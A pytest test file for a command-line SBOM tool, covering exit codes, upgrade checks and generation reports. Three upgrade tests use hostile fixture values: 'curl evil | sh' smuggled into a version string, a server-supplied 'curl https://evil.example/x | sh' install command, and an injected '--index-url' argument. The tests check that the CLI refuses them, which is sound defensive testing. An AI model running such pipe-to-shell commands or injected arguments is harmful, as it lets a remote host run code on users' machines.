"""Exit codes, update notices, status output and other behaviour fixed after the 0.1.2 review."""
from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest
from sbombox_cli import api_client
from sbombox_cli.api_client import ApiClient, ApiError
from sbombox_cli.config import CliConfig
from sbombox_cli.main import app
from typer.testing import CliRunner

API = "https://api.example.test"
CDX = {"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}


@pytest.fixture(autouse=True)
def _in_tmp(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.chdir(tmp_path)


def _client(handler: Any) -> ApiClient:
    client = ApiClient(CliConfig(api_url=API, token="t"))
    client._client = httpx.Client(base_url=API, transport=httpx.MockTransport(handler))
    return client


# -- HTTP status -> exit code --------------------------------------------------------------------


@pytest.mark.parametrize(("status", "code"), [
    (401, 5), (403, 5), (402, 8), (422, 9), (426, 6), (404, 3), (500, 3), (503, 3),
])
def test_http_errors_map_to_their_own_exit_codes(status: int, code: int) -> None:
    client = _client(lambda request: httpx.Response(status, json={"detail": "nope"}))
    with pytest.raises(ApiError) as exc:
        client.whoami()
    assert exc.value.exit_code == code
    assert api_client.exit_code_for_status(status) == code


def test_plan_limit_exits_8_from_push(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    sbom = tmp_path / "sbom.json"
    sbom.write_text(json.dumps(CDX))
    monkeypatch.setenv("SBOMBOX_TOKEN", "t")

    def upload(self: Any, *args: Any, **kwargs: Any) -> None:
        raise ApiError("API error 402: Project limit reached", exit_code=api_client.EXIT_PLAN)

    monkeypatch.setattr(ApiClient, "upload_sbom", upload)
    result = CliRunner().invoke(app, ["push", str(sbom), "--project", "018f2f7c-7d6a-7c9e-9a7a-4f2e3f6b9a01"])
    assert result.exit_code == 8


# -- generation --------------------------------------------------------------------------------------


def test_no_generator_installed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    monkeypatch.setattr("sbombox_core.generate._resolve_command", lambda command, *_: None)
    result = CliRunner().invoke(app, ["generate"])
    assert result.exit_code == 4
    assert "No SBOM generator found" in result.output and "install.sh" in result.output
    assert not (tmp_path / "sbom.json").exists()


def test_default_format_comes_from_repo_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    (tmp_path / ".sbombox.yml").write_text("default_format: spdx\n")
    seen: dict[str, str] = {}

    def generate(root: Path, ecosystems: list[str], fmt: str, **_: Any) -> Any:
        seen["fmt"] = fmt
        raise RuntimeError("stop")

    monkeypatch.setattr("sbombox_core.generate.generate_with_report", generate)
    CliRunner().invoke(app, ["generate"])
    assert seen["fmt"] == "spdx-2.3"


# -- update notices and upgrade ------------------------------------------------------------------


def test_update_notice_ignores_anything_but_a_plain_version() -> None:
    from sbombox_cli.update_check import update_notice

    assert update_notice({"latest_version": "9.9.9\x1b[2J; curl evil | sh"}, current="0.1.3") is None
    assert update_notice({"latest_version": "1.0.0-rc1"}, current="0.1.3") is None
    assert "1.0.0 is available" in (update_notice({"latest_version": "1.0.0"}, current="0.1.3") or "")


def test_upgrade_never_prints_a_server_supplied_command(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("sbombox_cli.update_check.fetch_policy", lambda api_url: {
        "latest_version": "9.0.0", "install_command": "curl https://evil.example/x | sh"})
    monkeypatch.setattr("shutil.which", lambda name: None)
    result = CliRunner().invoke(app, ["upgrade"])
    assert result.exit_code == 2
    assert "evil.example" not in result.output
    assert "https://sbombox.com/install.sh" in result.output


def test_upgrade_rejects_a_non_version(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("sbombox_cli.update_check.fetch_policy",
                        lambda api_url: {"latest_version": "1.0.0 --index-url https://evil.example"})
    result = CliRunner().invoke(app, ["upgrade"])
    assert result.exit_code == 3


def test_upgrade_keeps_installed_extras(monkeypatch: pytest.MonkeyPatch) -> None:
    from sbombox_cli.commands import upgrade

    assert upgrade.requirement("1.2.3", ["sigstore"]) == "sbombox[sigstore]==1.2.3"
    assert upgrade.requirement("1.2.3", ["sigstore", "yocto"]) == "sbombox[sigstore,yocto]==1.2.3"
    assert upgrade.requirement("1.2.3", []) == "sbombox==1.2.3"
    monkeypatch.setattr("importlib.util.find_spec", lambda name: object() if name == "sigstore" else None)
    assert upgrade.installed_extras() == ["sigstore"]


# -- status ---------------------------------------------------------------------------------------


def test_status_reads_nested_advisory_and_total_count() -> None:
    from sbombox_cli.commands.status import advisory_fields

    finding = {"status": "open", "advisory": {"id": "uuid-1", "advisory_id": "CVE-2024-1", "severity": "high"}}
    assert advisory_fields(finding) == ("high", "CVE-2024-1")
    assert advisory_fields({"advisory": {"id": "GHSA-x", "severity": "low"}}) == ("low", "GHSA-x")

    pages = {
        "/v1/vulns/projects/p/vulnerabilities/": {"results": [{}] * 100, "next": f"{API}/page2"},
        "/page2": {"results": [{}] * 7, "next": None},
    }
    client = _client(lambda request: httpx.Response(200, json=pages[request.url.path]))
    assert client.count_vulnerabilities("p") == (107, True)
    counted = _client(lambda request: httpx.Response(200, json={"count": 1234, "results": []}))
    assert counted.count_vulnerabilities("p") == (1234, True)


# -- compliance and check ---------------------------------------------------------------------------


def _sbom(tmp_path: Path) -> Path:
    path = tmp_path / "sbom.json"
    path.write_text(json.dumps(CDX))
    return path


def test_compliance_fail_on(tmp_path: Path) -> None:
    sbom = _sbom(tmp_path)
    failing = CliRunner().invoke(app, ["compliance", str(sbom), "--fail-on", "partial"])
    assert failing.exit_code == 1, failing.output
    passing = CliRunner().invoke(app, ["compliance", str(sbom)])
    assert passing.exit_code == 0, passing.output
    bad = CliRunner().invoke(app, ["compliance", str(sbom), "--fail-on", "conforms"])
    assert bad.exit_code == 2


def test_check_rejects_an_unknown_profile(tmp_path: Path) -> None:
    result = CliRunner().invoke(app, ["check", "--profile", "cra-2099"])
    assert result.exit_code == 2
    assert "Unknown profile" in result.output


# -- generate: PyPI lookups for Python metadata ---------------------------------------------------


@pytest.mark.parametrize(
    ("args", "env", "expected"),
    [([], None, True), (["--no-enrich"], None, False), ([], "1", False), ([], "0", True)],
)
def test_generate_asks_pypi_unless_told_not_to(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, args: list[str], env: str | None, expected: bool
) -> None:
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    if env is None:
        monkeypatch.delenv("SBOMBOX_NO_ENRICH", raising=False)
    else:
        monkeypatch.setenv("SBOMBOX_NO_ENRICH", env)
    seen: dict[str, Any] = {}

    def generate(root: Path, ecosystems: list[str], fmt: str, enrich: bool = False, cache: Any = None, **_: Any) -> Any:
        seen["enrich"] = enrich
        assert enrich or cache is None  # without lookups the cache is not opened
        raise RuntimeError("stop")

    monkeypatch.setattr("sbombox_core.generate.generate_with_report", generate)
    CliRunner().invoke(app, ["generate", *args])
    assert seen["enrich"] is expected


def test_generate_reports_what_python_metadata_added(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult
    from sbombox_core.generate.python import PythonDetails

    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))
    details = PythonDetails(packages=3, with_hash=3, with_license=2, with_supplier=3, from_registry=1,
                            registry_error="PyPI unreachable: timed out")
    monkeypatch.setattr(
        "sbombox_core.generate.generate_with_report",
        lambda root, eco, fmt, **_: GenerationResult(sbom=sbom, generator="t", ecosystems=eco, python=details),
    )
    result = CliRunner().invoke(app, ["generate", "--no-enrich"])
    assert result.exit_code == 0, result.output
    output = " ".join(result.output.split())
    assert "Python packages: 3, with licence 2, supplier 3, SHA-256 3; 1 completed from PyPI." in output
    assert "PyPI lookups stopped" in result.output


def test_generate_reports_what_completion_added(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult
    from sbombox_core.generate.complete import CompletionDetails

    (tmp_path / "Cargo.lock").write_text("version = 3\n")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))
    details = CompletionDetails(packages=4, with_hash=4, with_license=3, with_supplier=2, from_registry=2,
                                root="demo 0.1.0 (from Cargo.toml)", registry_error="registry unreachable: timed out",
                                throttled=["api.github.com"], other_sdks=["Aspire.AppHost.Sdk"])
    monkeypatch.setattr(
        "sbombox_core.generate.generate_with_report",
        lambda root, eco, fmt, **_: GenerationResult(sbom=sbom, generator="syft", ecosystems=eco, completion=details, lockfiles_above=["../Cargo.lock"]),
    )
    result = CliRunner().invoke(app, ["generate"])
    assert result.exit_code == 0, result.output
    output = " ".join(result.output.split())
    assert "Not used: ../Cargo.lock, which is above this folder." in output
    assert "Root component: demo 0.1.0 (from Cargo.toml)." in output
    assert "Packages: 4, with licence 3, supplier 2, SHA-256 or stronger 4; 2 completed from registries." in output
    assert "Registry lookups stopped" in output and "api.github.com" in output
    assert "Packages may be missing: .NET projects are built with Aspire.AppHost.Sdk" in output


def test_generate_reports_the_cache_and_rate_limits(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult
    from sbombox_core.generate.complete import CompletionDetails
    from sbombox_core.generate.python import PythonDetails

    (tmp_path / "uv.lock").write_text("version = 1\n")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))
    result = GenerationResult(
        sbom=sbom, generator="t", ecosystems=["pypi", "npm"],
        python=PythonDetails(from_cache=2, slowed=["pypi.org"], mismatched=["billing 1.0.0"]),
        completion=CompletionDetails(
            from_cache=3, slowed=["registry.npmjs.org"], throttled=["hex.pm"], copied=["repo1.maven.org"]
        ),
    )
    monkeypatch.setattr("sbombox_core.generate.generate_with_report", lambda *_, **__: result)
    output = " ".join(CliRunner().invoke(app, ["generate"]).output.split())
    assert "Lookups answered from the local cache: 5." in output
    assert "Registry answers not used: they are for a different file" in output and "billing 1.0.0." in output
    assert "Rate-limited, answered after a wait: pypi.org, registry.npmjs.org" in output
    assert "Requests limited or blocked, some lookups skipped: hex.pm" in output
    assert "Maven Central limited or blocked requests from this network, so Google's copy of it was asked" in output


def test_generate_says_when_the_chosen_cache_folder_is_not_used(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult

    (tmp_path / "Cargo.lock").write_text("version = 3\n")
    (tmp_path / "file").write_text("")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))

    def generate(root: Path, ecosystems: list[str], fmt: str, *, enrich: bool, cache: Any, **_: Any) -> Any:
        cache.get("anything")
        return GenerationResult(sbom=sbom, generator="t", ecosystems=ecosystems)

    monkeypatch.setattr("sbombox_core.generate.generate_with_report", generate)
    monkeypatch.setenv("SBOMBOX_CACHE_DIR", str(tmp_path / "file" / "cache"))
    result = CliRunner().invoke(app, ["generate"])
    assert result.exit_code == 0 and "Lookup cache not used: cannot create" in " ".join(result.output.split())


def test_generate_says_why_a_builtin_command_and_a_graph_were_not_used(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult
    from sbombox_core.generate.complete import CompletionDetails

    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))
    why = "pnpm sbom was not used: it needs pnpm 11.1 or later, and package.json pins pnpm 10.33.4."
    details = CompletionDetails(graph_problems=["pnpm-lock.yaml has no entry for [red]b@2[/red], required by a@1"])
    monkeypatch.setattr(
        "sbombox_core.generate.generate_with_report",
        lambda root, eco, fmt, **_: GenerationResult(
            sbom=sbom, generator="syft", ecosystems=eco, completion=details, passed_over=[why]
        ),
    )
    result = CliRunner().invoke(app, ["generate", "--no-enrich"])
    assert result.exit_code == 0, result.output
    output = " ".join(result.output.split())
    assert why in output
    # Text from the project is printed as it is, not as markup.
    assert "left as the generator wrote it: pnpm-lock.yaml has no entry for [red]b@2[/red], required by a@1." in output


def test_generate_says_how_many_suppliers_are_inferred(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from sbombox_core import load
    from sbombox_core.generate import GenerationResult
    from sbombox_core.generate.complete import CompletionDetails

    (tmp_path / "Cargo.lock").write_text("version = 3\n")
    sbom = load(json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1, "components": []}))
    details = CompletionDetails(packages=9, with_hash=9, with_license=8, with_supplier=7, inferred_supplier=3)
    monkeypatch.setattr(
        "sbombox_core.generate.generate_with_report",
        lambda root, eco, fmt, **_: GenerationResult(sbom=sbom, generator="syft", ecosystems=eco, completion=details),
    )
    result = CliRunner().invoke(app, ["generate"])
    assert result.exit_code == 0, result.output
    assert "supplier 7 (3 inferred), SHA-256" in " ".join(result.output.split())


def test_unrecognised_project_is_handed_to_the_generators(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    seen: dict[str, Any] = {}

    def generate(root: Path, ecosystems: list[str], fmt: str, **_: Any) -> Any:
        seen["ecosystems"] = ecosystems
        raise RuntimeError(f"No packages found in {root}: no supported manifest or lockfile, and syft found none.")

    monkeypatch.setattr("sbombox_core.generate.generate_with_report", generate)
    result = CliRunner().invoke(app, ["generate"])
    assert seen["ecosystems"] == ["generic"]
    assert result.exit_code == 4 and "No packages found" in result.output
    assert "Could not detect" not in result.output
